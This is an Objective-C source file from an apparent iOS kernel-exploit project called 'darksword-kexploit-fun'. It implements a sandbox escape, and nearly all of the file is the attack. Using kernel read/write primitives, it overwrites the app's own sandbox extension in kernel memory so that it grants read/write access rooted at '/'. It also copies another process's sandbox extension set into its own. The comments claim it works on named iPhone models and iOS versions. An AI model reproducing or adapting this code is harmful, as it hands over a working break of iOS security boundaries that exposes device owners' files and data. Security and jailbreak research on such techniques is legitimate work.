//
//  sandbox.m
//  darksword-kexploit-fun
//
//  Created by seo on 4/6/26.
//

#import <Foundation/Foundation.h>
#import <sys/mount.h>
#import <sys/stat.h>

#include <string.h>
#include <unistd.h>

#import "sandbox.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/krw.h"
#import "../kexploit/kutils.h"
#import "../kexploit/vnode.h"
#import "../kexploit/offsets.h"
#import "../research/sandbox_research.h"
#import "../kexploit/kexploit_opa334.h"


// The original idea is from https://x.com/CrazyMind90/status/2040484080622465056
// Kudos to CrazyMind90 for revealing new sbx escape technique!
// This is almost same behavior with sandbox_extension_consume with r/w on root
// Confirmed works on iPhone 14 Pro/17.2.1, iPhone SE3/26.0

int check_sandbox_path_rw(const char *path) {
    if (path == NULL) return -1;

    pid_t pid = getpid();
    int r = sandbox_check(pid, "file-read-data",
                          SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT, path);
    int w = sandbox_check(pid, "file-write-data",
                          SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT, path);
    return (r == 0 && w == 0) ? 0 : -1;
}

int check_sandbox_var_rw(void) {
    return check_sandbox_path_rw("/private/var");
}

static void sandbox_report_path(const char *path) {
    if (path == NULL) return;
    if (check_sandbox_path_rw(path) == 0) {
        printf("[+] sandbox: read/write OK: %s\n", path);
    } else {
        printf("[!] sandbox: read/write denied: %s\n", path);
    }
}

static int sandbox_patch_container_node(uint64_t ext_set_kptr,
                                        uint64_t ext_class_node_kptr,
                                        struct extension_class_node *node) {
    uint64_t ext_kptr = (uint64_t)node->ext_list_head;
    if (!is_kaddr_valid(ext_kptr)) {
        printf("[!] sandbox: container bucket has invalid ext list (%#llx)\n",
               (unsigned long long)ext_kptr);
        return -1;
    }

    struct extension ext = {0};
    kreadbuf(ext_kptr, &ext, sizeof(ext));

    uint64_t path_buf = (uint64_t)ext.data_ptr;
    if (!is_kaddr_valid(path_buf)) {
        printf("[!] sandbox: extension has invalid path buffer (%#llx)\n",
               (unsigned long long)path_buf);
        return -1;
    }

    printf("[+] sandbox: patching container extension ext=%#llx path_buf=%#llx\n",
           (unsigned long long)ext_kptr, (unsigned long long)path_buf);

    // Turn the container extension into a read/write extension for "/".
    uint8_t root_path[] = { '/', '\0' };
    kwritebuf(path_buf, root_path, 2);

    const char *new_class = "com.apple.app-sandbox.read-write";
    kwritebuf(path_buf + 2, (void *)new_class, strlen(new_class) + 1);

    uint8_t cn_buf[0x20] = {0};
    kreadbuf(ext_class_node_kptr, cn_buf, 0x20);
    *(uint64_t *)(cn_buf + offsetof(struct extension_class_node, class_name)) = path_buf + 2;
    kwrite_zone_element(ext_class_node_kptr, cn_buf, 0x20);

    kwrite64(ext_kptr + offsetof(struct extension, path_len), 1);
    kwrite8(ext_kptr + offsetof(struct extension, file.consumed), 1);
    kwrite8(ext_kptr + offsetof(struct extension, file.storage_class), SC_ISSUED);

    struct stat st;
    if (stat("/", &st) == 0) {
        kwrite32(ext_kptr + offsetof(struct extension, file.st_dev), (uint32_t)st.st_dev);
        kwrite64(ext_kptr + offsetof(struct extension, st_ino), (uint64_t)st.st_ino);
    }

    // Make the patched class the active FILE bucket.
    kwrite64(ext_set_kptr + offsetof(struct extension_set, type_buckets[0]),
             ext_class_node_kptr);

    return check_sandbox_var_rw();
}

int patch_sandbox_ext(void) {
    printf("[*] sandbox: resolving our credential label...\n");

    uint64_t self_proc = proc_self();
    if (!self_proc) {
        printf("[-] sandbox: proc_self() failed\n");
        return -1;
    }

    uint64_t label = proc_get_cred_label(self_proc);
    if (!is_kaddr_valid(label)) {
        printf("[-] sandbox: invalid credential label (%#llx)\n",
               (unsigned long long)label);
        return -1;
    }

    uint64_t sbx = label_get_sandbox(label);
    if (!is_kaddr_valid(sbx)) {
        printf("[-] sandbox: invalid sandbox label (%#llx)\n",
               (unsigned long long)sbx);
        return -1;
    }

    struct sandbox_label sbx_lbl = {0};
    kreadbuf(sbx, &sbx_lbl, sizeof(struct sandbox_label));
    uint64_t ext_set_kptr = (uint64_t)sbx_lbl.extension_set;
    if (!is_kaddr_valid(ext_set_kptr)) {
        printf("[-] sandbox: invalid extension_set (%#llx)\n",
               (unsigned long long)ext_set_kptr);
        return -1;
    }
    printf("[*] sandbox: extension_set = %#llx\n",
           (unsigned long long)ext_set_kptr);

    struct extension_set ext_set = {0};
    kreadbuf(ext_set_kptr, &ext_set, sizeof(struct extension_set));

    BOOL patched = NO;
    for (int i = 0; i < 9 && !patched; i++) {
        uint64_t node_ptr = (uint64_t)ext_set.type_buckets[i];
        int guard = 0;

        while (is_kaddr_valid(node_ptr) && guard++ < 64) {
            struct extension_class_node ext_class_node = {0};
            kreadbuf(node_ptr, &ext_class_node, sizeof(ext_class_node));

            if (is_kaddr_valid((uint64_t)ext_class_node.class_name)) {
                char name[256] = {0};
                kreadbuf((uint64_t)ext_class_node.class_name, name, sizeof(name) - 1);
                name[sizeof(name) - 1] = '\0';

                if (strstr(name, "com.apple.sandbox.container") != NULL) {
                    printf("[*] sandbox: found container class in bucket %d\n", i);
                    if (sandbox_patch_container_node(ext_set_kptr, node_ptr,
                                                     &ext_class_node) == 0) {
                        patched = YES;
                        break;
                    }
                }
            }

            node_ptr = (uint64_t)ext_class_node.next;
        }
    }

    if (!patched) {
        printf("[-] sandbox: no usable container extension found\n");
        return -1;
    }

    printf("[+] sandbox: escape applied successfully\n");

    // Report the paths the file manager relies on. The r/w extension is rooted
    // at "/", so every path below should now be writable.
    sandbox_report_path("/");
    sandbox_report_path("/private/var");
    sandbox_report_path("/var/mobile");
    sandbox_report_path("/var/containers/Bundle/Application");
    sandbox_report_path("/var/containers/Data/Application");
    sandbox_report_path("/var/mobile/Containers/Data/Application");

    return 0;
}

int borrow_sandbox_ext(const char* process) {
    //
    uint64_t self_label = proc_get_cred_label(proc_self());
    uint64_t self_sbx = label_get_sandbox(self_label);

    struct sandbox_label self_sbx_lbl = {0};
    kreadbuf(self_sbx, &self_sbx_lbl, sizeof(struct sandbox_label));
    uint64_t self_ext_set_kptr = (uint64_t)self_sbx_lbl.extension_set;
    printf("self_sbx_lbl->ext_set = 0x%llx\n", self_ext_set_kptr);

    uint64_t victim_label = proc_get_cred_label(proc_find_by_name(process));
    uint64_t victim_sbx = label_get_sandbox(victim_label);

    struct sandbox_label victim_sbx_lbl = {0};
    kreadbuf(victim_sbx, &victim_sbx_lbl, sizeof(struct sandbox_label));
    uint64_t victim_ext_set_kptr = (uint64_t)victim_sbx_lbl.extension_set;
    printf("victim_sbx_lbl->ext_set = 0x%llx\n", victim_ext_set_kptr);


    struct extension_set self_ext_set = {0};
    kreadbuf(self_ext_set_kptr, &self_ext_set, sizeof(struct extension_set));
    struct extension_set victim_ext_set = {0};
    kreadbuf(victim_ext_set_kptr, &victim_ext_set, sizeof(struct extension_set));

    for(int i = 0; i < 9; i++) {
        uint64_t what = kread64(victim_ext_set_kptr + offsetof(struct extension_set, type_buckets[i]));
        kwrite64(self_ext_set_kptr + offsetof(struct extension_set, type_buckets[i]), what);
    }

    return 0;
}
